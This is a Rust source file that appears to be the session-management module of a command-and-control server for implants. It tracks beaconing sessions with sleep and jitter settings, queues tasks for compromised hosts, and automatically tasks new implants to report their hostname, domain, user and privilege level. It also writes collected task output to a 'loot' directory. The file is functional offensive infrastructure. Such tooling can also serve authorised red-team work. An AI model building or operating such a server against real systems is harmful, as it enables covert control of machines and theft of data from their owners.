use chrono::{DateTime, Utc};
use shared::protocol::{Beacon, HostInfo, Task, TaskOp, TaskResult};
use std::collections::HashMap;
use uuid::Uuid;
use std::fs;
use std::io::Write;
use std::path::PathBuf;

/// A task result with the timestamp it was received by the server.
#[derive(Debug, Clone)]
pub struct TimestampedResult {
    pub result: TaskResult,
    pub received_at: DateTime<Utc>,
}

/// A connected implant session.
#[derive(Debug, Clone)]
pub struct Session {
    pub id: String,
    pub info: Option<HostInfo>,
    pub first_seen: DateTime<Utc>,
    pub last_seen: DateTime<Utc>,
    pub sleep_interval: u64,
    pub jitter: f64,
    /// Tasks queued for this implant, not yet delivered.
    pub pending_tasks: Vec<Task>,
    /// Results received from completed tasks.
    pub task_results: Vec<TimestampedResult>,
}

impl Session {
    pub fn new(id: String, info: Option<HostInfo>) -> Self {
        let now = Utc::now();
        Self {
            id,
            info,
            first_seen: now,
            last_seen: now,
            sleep_interval: 10,
            jitter: 0.2,
            pending_tasks: vec![],
            task_results: vec![],
        }
    }

    /// Queue a task for delivery on next check-in.
    pub fn queue_task(&mut self, task: Task) {
        self.pending_tasks.push(task);
    }

    /// Drain pending tasks — returns them and clears the queue.
    pub fn drain_tasks(&mut self) -> Vec<Task> {
        std::mem::take(&mut self.pending_tasks)
    }

    /// Record task results from the implant.
    /// Also flushes to disk for persistence across server restarts.
    pub fn record_results(&mut self, results: Vec<TaskResult>) {
        if self.info.is_none() {
            for r in &results {
                if r.success {
                    if let Ok(info) = serde_json::from_str::<HostInfo>(&r.output) {
                        if !info.hostname.is_empty() {
                            self.info = Some(info);
                            break;
                        }
                    }
                }
            }
        }

        let now = Utc::now();
        for r in &results {
            self.flush_result_to_disk(r);
        }
        self.task_results.extend(results.into_iter().map(|r| TimestampedResult {
            result: r,
            received_at: now,
        }));

        // Keep in-memory results capped to prevent OOM on long engagements
        const MAX_IN_MEMORY: usize = 500;
        if self.task_results.len() > MAX_IN_MEMORY {
            let excess = self.task_results.len() - MAX_IN_MEMORY;
            self.task_results.drain(0..excess);
        }
    }

    /// Write a result to disk under loot/<session_id_prefix>/.
    fn flush_result_to_disk(&self, result: &TaskResult) {
        let loot_dir = PathBuf::from("loot").join(&self.id[..8]);
        if fs::create_dir_all(&loot_dir).is_err() {
            return;
        }

        let filename = format!("{}_{}.txt", &result.task_id[..8],
            chrono::Utc::now().format("%Y%m%d_%H%M%S"));
        let filepath = loot_dir.join(&filename);

        if let Ok(mut file) = fs::File::create(&filepath) {
            let status = if result.success { "OK" } else { "FAIL" };
            let _ = writeln!(file, "Task: {}", result.task_id);
            let _ = writeln!(file, "Status: {status}");
            let _ = writeln!(file, "Time: {}", chrono::Utc::now());
            let _ = writeln!(file, "---");
            let _ = write!(file, "{}", result.output);
        }
    }

    /// Short display string for session listing.
    pub fn summary(&self) -> String {
        let info_str = match &self.info {
            Some(i) => format!(
                "{}\\{} @ {} ({})",
                i.domain, i.username, i.hostname, i.integrity
            ),
            None => "unknown".into(),
        };
        let ago = Utc::now()
            .signed_duration_since(self.last_seen)
            .num_seconds();
        format!(
            "{} | {} | last seen {}s ago | sleep {}s ±{:.0}%",
            &self.id[..8],
            info_str,
            ago,
            self.sleep_interval,
            self.jitter * 100.0
        )
    }
}

pub struct SessionStore {
    pub sessions: HashMap<String, Session>,
}

impl SessionStore {
    pub fn new() -> Self {
        Self {
            sessions: HashMap::new(),
        }
    }

    /// Process an incoming beacon — update or create session, return pending tasks.
    pub fn process_beacon(&mut self, beacon: Beacon) -> Vec<Task> {
        let is_new = !self.sessions.contains_key(&beacon.id);

        let session = self
            .sessions
            .entry(beacon.id.clone())
            .or_insert_with(|| Session::new(beacon.id.clone(), beacon.info.clone()));

        session.last_seen = Utc::now();

        if let Some(info) = beacon.info {
            session.info = Some(info);
        }

        if !beacon.results.is_empty() {
            session.record_results(beacon.results);
        }

        // Auto-identify: new session with no host info gets a SitRep task
        // so the implant sends back host metadata on the very next check-in
        if is_new && session.info.is_none() {
            session.queue_task(Task {
                id: Uuid::new_v4().to_string(),
                op: TaskOp::SitRep,
            });
        }

        session.drain_tasks()
    }

    pub fn get(&self, id: &str) -> Option<&Session> {
        // Allow prefix match
        if let Some(s) = self.sessions.get(id) {
            return Some(s);
        }
        // Try prefix
        let matches: Vec<_> = self
            .sessions
            .iter()
            .filter(|(k, _)| k.starts_with(id))
            .collect();
        if matches.len() == 1 {
            Some(matches[0].1)
        } else {
            None
        }
    }

    pub fn get_mut(&mut self, id: &str) -> Option<&mut Session> {
        if self.sessions.contains_key(id) {
            return self.sessions.get_mut(id);
        }
        let matches: Vec<String> = self
            .sessions
            .keys()
            .filter(|k| k.starts_with(id))
            .cloned()
            .collect();
        if matches.len() == 1 {
            self.sessions.get_mut(&matches[0])
        } else {
            None
        }
    }
}
